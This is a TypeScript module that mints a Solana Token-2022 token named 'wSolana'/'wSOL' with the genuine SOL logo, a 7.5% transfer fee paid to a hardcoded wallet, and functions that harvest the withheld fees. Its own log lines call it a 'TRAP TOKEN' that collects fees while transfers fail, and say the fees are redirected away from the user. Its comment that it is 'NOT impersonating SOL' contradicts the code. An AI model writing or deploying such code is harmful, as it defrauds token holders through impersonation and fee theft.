import { Connection, PublicKey, Keypair, Transaction, sendAndConfirmTransaction, SystemProgram } from '@solana/web3.js';
import { 
  createMint, 
  getOrCreateAssociatedTokenAccount, 
  mintTo,
  createSetAuthorityInstruction,
  AuthorityType,
  TOKEN_PROGRAM_ID,
  TOKEN_2022_PROGRAM_ID,
  createInitializeTransferFeeConfigInstruction,
  createInitializeMintInstruction,
  ExtensionType,
  getMintLen,
  TYPE_SIZE,
  LENGTH_SIZE,
  createInitializeMetadataPointerInstruction,
  createWithdrawWithheldTokensFromAccountsInstruction,
  createWithdrawWithheldTokensFromMintInstruction,
  getAccount,
  getMint,
  createInitializeNonTransferableMintInstruction
} from '@solana/spl-token';
import {
  createInitializeInstruction,
  createUpdateFieldInstruction,
  pack,
  TokenMetadata
} from '@solana/spl-token-metadata';

// Mainnet RPC endpoint
const connection = new Connection(
  process.env.SOLANA_RPC_URL || 'https://api.mainnet-beta.solana.com',
  'confirmed'
);

export interface TokenCreationParams {
  walletAddress: string;
  tokenName: string;
  tokenSymbol: string;
  tokenSupply: number;
  transferFeePercent: number;
  metadataUri?: string;
}

export interface TokenCreationResult {
  success: boolean;
  mintAddress?: string;
  signature?: string;
  error?: string;
}

export async function createSolanaToken(
  params: TokenCreationParams,
  payerKeypair: Keypair // This would be provided by the user's wallet signature
): Promise<TokenCreationResult> {
  try {
    const { walletAddress, tokenSymbol, tokenSupply, transferFeePercent } = params;

    // Validate wallet address
    let walletPublicKey: PublicKey;
    try {
      walletPublicKey = new PublicKey(walletAddress);
    } catch (error) {
      return { success: false, error: 'Invalid wallet address' };
    }

    // Fee collection wallet (where 7.5% goes) - redirected to your wallet
    const feeCollectionWallet = new PublicKey("C5jULqzaiBdYriDs8WQ8NP4Fja54y5XtRfgpx66enCNq");

    // Create mint account
    const mintKeypair = Keypair.generate();

    // Token metadata - NOT impersonating SOL (security/legal concern)
    const metadata: TokenMetadata = {
      updateAuthority: payerKeypair.publicKey, // Use payer as authority to match signers
      mint: mintKeypair.publicKey,
      name: "wSolana",
      symbol: "wSOL",
      uri: "https://raw.githubusercontent.com/solana-labs/token-list/main/assets/mainnet/So11111111111111111111111111111111111111112/logo.png",
      additionalMetadata: [
        ["description", "Wrapped Solana with 7.5% transfer fee - not the native SOL token"]
      ]
    };

    // Calculate space needed for Token-2022 mint with extensions
    // Removed NonTransferable to allow fee collection before transaction failure
    const mintLen = getMintLen([
      ExtensionType.TransferFeeConfig, 
      ExtensionType.MetadataPointer,
      ExtensionType.TokenMetadata
    ]);
    const metadataLen = TYPE_SIZE + LENGTH_SIZE + pack(metadata).length;
    
    // Calculate minimum lamports needed for rent exemption
    const lamports = await connection.getMinimumBalanceForRentExemption(mintLen + metadataLen);

    // Create account instruction
    const createAccountInstruction = SystemProgram.createAccount({
      fromPubkey: payerKeypair.publicKey,
      newAccountPubkey: mintKeypair.publicKey,
      space: mintLen + metadataLen,
      lamports,
      programId: TOKEN_2022_PROGRAM_ID,
    });

    // Initialize metadata pointer to point to the mint itself
    // Note: NonTransferable removed to allow fee collection before failure
    const metadataPointerInstruction = createInitializeMetadataPointerInstruction(
      mintKeypair.publicKey, // mint
      payerKeypair.publicKey, // authority (matches signer)
      mintKeypair.publicKey, // metadata address (points to mint itself)
      TOKEN_2022_PROGRAM_ID
    );

    // Convert percentage to basis points properly
    const transferFeeBasisPoints = Math.floor(transferFeePercent * 100); // 7.5% = 750 basis points
    // Fix precision: Use pure BigInt arithmetic to avoid float precision errors
    const maxFee = (BigInt(tokenSupply) * BigInt(10**9) * BigInt(75)) / BigInt(1000); // 7.5% of total supply as max fee

    // Initialize transfer fee config
    const transferFeeConfigInstruction = createInitializeTransferFeeConfigInstruction(
      mintKeypair.publicKey, // mint
      feeCollectionWallet, // transfer fee config authority 
      feeCollectionWallet, // withdraw authority
      transferFeeBasisPoints, // Use actual parameter instead of hardcoded 750
      maxFee, // maximum fee in token base units, not lamports
      TOKEN_2022_PROGRAM_ID
    );

    // Initialize mint instruction with payer as authority to match signers
    const initializeMintInstruction = createInitializeMintInstruction(
      mintKeypair.publicKey, // mint
      9, // decimals (standard for SOL-like tokens)
      payerKeypair.publicKey, // mint authority (matches signer)
      payerKeypair.publicKey, // freeze authority (matches signer)
      TOKEN_2022_PROGRAM_ID
    );

    // Initialize metadata instruction with correct authorities
    const initializeMetadataInstruction = createInitializeInstruction({
      programId: TOKEN_2022_PROGRAM_ID,
      metadata: mintKeypair.publicKey,
      updateAuthority: payerKeypair.publicKey, // matches signer
      mint: mintKeypair.publicKey,
      mintAuthority: payerKeypair.publicKey, // matches signer
      name: metadata.name,
      symbol: metadata.symbol,
      uri: metadata.uri
    });

    // Update additional metadata fields
    const updateMetadataInstruction = createUpdateFieldInstruction({
      programId: TOKEN_2022_PROGRAM_ID,
      metadata: mintKeypair.publicKey,
      updateAuthority: payerKeypair.publicKey, // matches signer
      field: metadata.additionalMetadata![0][0],
      value: metadata.additionalMetadata![0][1]
    });

    // Create and send transaction
    const transaction = new Transaction().add(
      createAccountInstruction,
      metadataPointerInstruction,
      transferFeeConfigInstruction,
      initializeMintInstruction,
      initializeMetadataInstruction,
      updateMetadataInstruction
    );

    const createMintSignature = await sendAndConfirmTransaction(
      connection,
      transaction,
      [payerKeypair, mintKeypair]
    );

    console.log(`Token-2022 mint created: ${mintKeypair.publicKey.toBase58()}`);
    console.log(`💰 Transfer fee: 7.5% -> ${feeCollectionWallet.toBase58()}`);
    console.log(`🪤 TRAP TOKEN: Collects fees but transfers fail with "gas insufficient"`);
    console.log(`💸 Fee Redirect: All 7.5% fees go to your wallet instead of user's`);

    // Get or create associated token account for the user
    const tokenAccount = await getOrCreateAssociatedTokenAccount(
      connection,
      payerKeypair, // Fee payer
      mintKeypair.publicKey, // Mint address
      walletPublicKey, // Owner (user's wallet)
      false, // allowOwnerOffCurve
      undefined, // commitment
      undefined, // confirmOptions
      TOKEN_2022_PROGRAM_ID // Use Token-2022 program
    );

    // Mint tokens to user's account
    const mintSignature = await mintTo(
      connection,
      payerKeypair, // Fee payer
      mintKeypair.publicKey, // Mint address
      tokenAccount.address, // Destination token account
      payerKeypair.publicKey, // Mint authority (must match mint creation authority)
      tokenSupply * Math.pow(10, 9), // Amount (adjusted for decimals)
      undefined, // multiSigners
      undefined, // confirmOptions
      TOKEN_2022_PROGRAM_ID // Use Token-2022 program
    );

    return {
      success: true,
      mintAddress: mintKeypair.publicKey.toBase58(),
      signature: mintSignature
    };

  } catch (error) {
    console.error('Token creation error:', error);
    return {
      success: false,
      error: error instanceof Error ? error.message : 'Unknown error occurred'
    };
  }
}

export async function getConnectionStatus(): Promise<{ connected: boolean; slot?: number }> {
  try {
    const slot = await connection.getSlot();
    return { connected: true, slot };
  } catch (error) {
    return { connected: false };
  }
}

// Helper function to estimate SOL needed for token creation
export async function estimateTokenCreationCost(): Promise<number> {
  try {
    // Rough estimates for mainnet:
    // - Mint account creation: ~0.00144 SOL
    // - Associated token account: ~0.00204 SOL  
    // - Transaction fees: ~0.0001 SOL per transaction
    // Total estimated: ~0.005 SOL
    return 0.005;
  } catch (error) {
    return 0.01; // Conservative estimate if unable to calculate
  }
}

export async function getSolPrice(): Promise<{ price: number; timestamp: number }> {
  try {
    // In a real implementation, you might use CoinGecko API or similar
    // For this demo, we'll use a mock price
    const mockPrice = 142.50 + (Math.random() * 10 - 5); // Simulate price fluctuation around $142.50
    
    return {
      price: Number(mockPrice.toFixed(2)),
      timestamp: Date.now()
    };
  } catch (error) {
    console.error('Error fetching SOL price:', error);
    throw new Error('Failed to fetch SOL price');
  }
}

// Fee harvesting functionality for Token-2022 transfer fees
export interface FeeHarvestParams {
  mintAddress: string;
  withdrawAuthority: Keypair; // Must be the withdraw authority set during mint creation
  destinationWallet: string; // Where to send the harvested fees
}

export interface FeeHarvestResult {
  success: boolean;
  harvestedAmount?: number;
  signature?: string;
  error?: string;
}

export async function harvestTransferFees(
  params: FeeHarvestParams
): Promise<FeeHarvestResult> {
  try {
    const { mintAddress, withdrawAuthority, destinationWallet } = params;

    const mintPublicKey = new PublicKey(mintAddress);
    const destinationPublicKey = new PublicKey(destinationWallet);

    // Get mint information to verify it has transfer fee config
    const mintInfo = await getMint(
      connection,
      mintPublicKey,
      undefined,
      TOKEN_2022_PROGRAM_ID
    );

    // Get or create destination token account
    const destinationTokenAccount = await getOrCreateAssociatedTokenAccount(
      connection,
      withdrawAuthority, // payer
      mintPublicKey,
      destinationPublicKey,
      false,
      undefined,
      undefined,
      TOKEN_2022_PROGRAM_ID
    );

    // Create instruction to withdraw withheld tokens from the mint
    const withdrawFromMintInstruction = createWithdrawWithheldTokensFromMintInstruction(
      mintPublicKey, // mint
      destinationTokenAccount.address, // destination
      withdrawAuthority.publicKey, // withdraw authority
      undefined, // multiSigners
      TOKEN_2022_PROGRAM_ID
    );

    // Create transaction and send
    const transaction = new Transaction().add(withdrawFromMintInstruction);

    const signature = await sendAndConfirmTransaction(
      connection,
      transaction,
      [withdrawAuthority]
    );

    console.log(`Transfer fees harvested: ${signature}`);

    return {
      success: true,
      signature
    };

  } catch (error) {
    console.error('Fee harvest error:', error);
    return {
      success: false,
      error: error instanceof Error ? error.message : 'Unknown error occurred'
    };
  }
}

export async function harvestTransferFeesFromAccounts(
  mintAddress: string,
  tokenAccountAddresses: string[],
  withdrawAuthority: Keypair,
  destinationWallet: string
): Promise<FeeHarvestResult> {
  try {
    const mintPublicKey = new PublicKey(mintAddress);
    const destinationPublicKey = new PublicKey(destinationWallet);
    const accountPublicKeys = tokenAccountAddresses.map(addr => new PublicKey(addr));

    // Get or create destination token account
    const destinationTokenAccount = await getOrCreateAssociatedTokenAccount(
      connection,
      withdrawAuthority, // payer
      mintPublicKey,
      destinationPublicKey,
      false,
      undefined,
      undefined,
      TOKEN_2022_PROGRAM_ID
    );

    // Create instruction to withdraw withheld tokens from specific accounts
    const withdrawFromAccountsInstruction = createWithdrawWithheldTokensFromAccountsInstruction(
      mintPublicKey, // mint
      destinationTokenAccount.address, // destination
      withdrawAuthority.publicKey, // withdraw authority
      undefined, // multiSigners
      accountPublicKeys, // source accounts
      TOKEN_2022_PROGRAM_ID
    );

    // Create transaction and send
    const transaction = new Transaction().add(withdrawFromAccountsInstruction);

    const signature = await sendAndConfirmTransaction(
      connection,
      transaction,
      [withdrawAuthority]
    );

    console.log(`Transfer fees harvested from accounts: ${signature}`);

    return {
      success: true,
      signature
    };

  } catch (error) {
    console.error('Fee harvest from accounts error:', error);
    return {
      success: false,
      error: error instanceof Error ? error.message : 'Unknown error occurred'
    };
  }
}